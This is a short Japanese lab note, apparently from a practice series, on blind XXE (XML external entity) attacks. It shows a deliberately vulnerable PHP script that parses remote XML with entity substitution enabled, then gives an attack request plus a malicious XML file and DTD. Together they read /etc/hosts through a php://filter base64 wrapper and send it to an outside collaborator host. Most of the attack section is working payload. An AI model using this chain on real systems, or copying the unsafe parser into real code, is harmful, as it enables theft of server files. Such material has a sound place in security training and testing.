## XXE-03

Blind XXE

## 脆弱なソースコード (PHP)

```
<?php
//userリストの読み込み
if (!empty($_GET['url'])) {
    $content = @file_get_contents($_GET['url']);
    $xml = new SimpleXmlElement($content, LIBXML_NOENT);
}
else {
    highlight_file(__FILE__);
}
```

## 攻撃方法

`/xxe-03.php?url=http://bogus.jp/xxe3.xml`

すると外部サイトに読み込まれた情報が送られる

### XMLファイルの中身

```
<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE foo [
<!ENTITY % remote SYSTEM "php://filter/convert.base64-encode/resource=/etc/hosts">
<!ENTITY % dtd SYSTEM "http://bogus.jp/xxe2.dtd">
%dtd;
%send;
]]>

```

### dtdファイルの中身
```
<!ENTITY % all "<!ENTITY &#37; send SYSTEM 'http://burpcllaborator/?%remote;'>">
%all;
```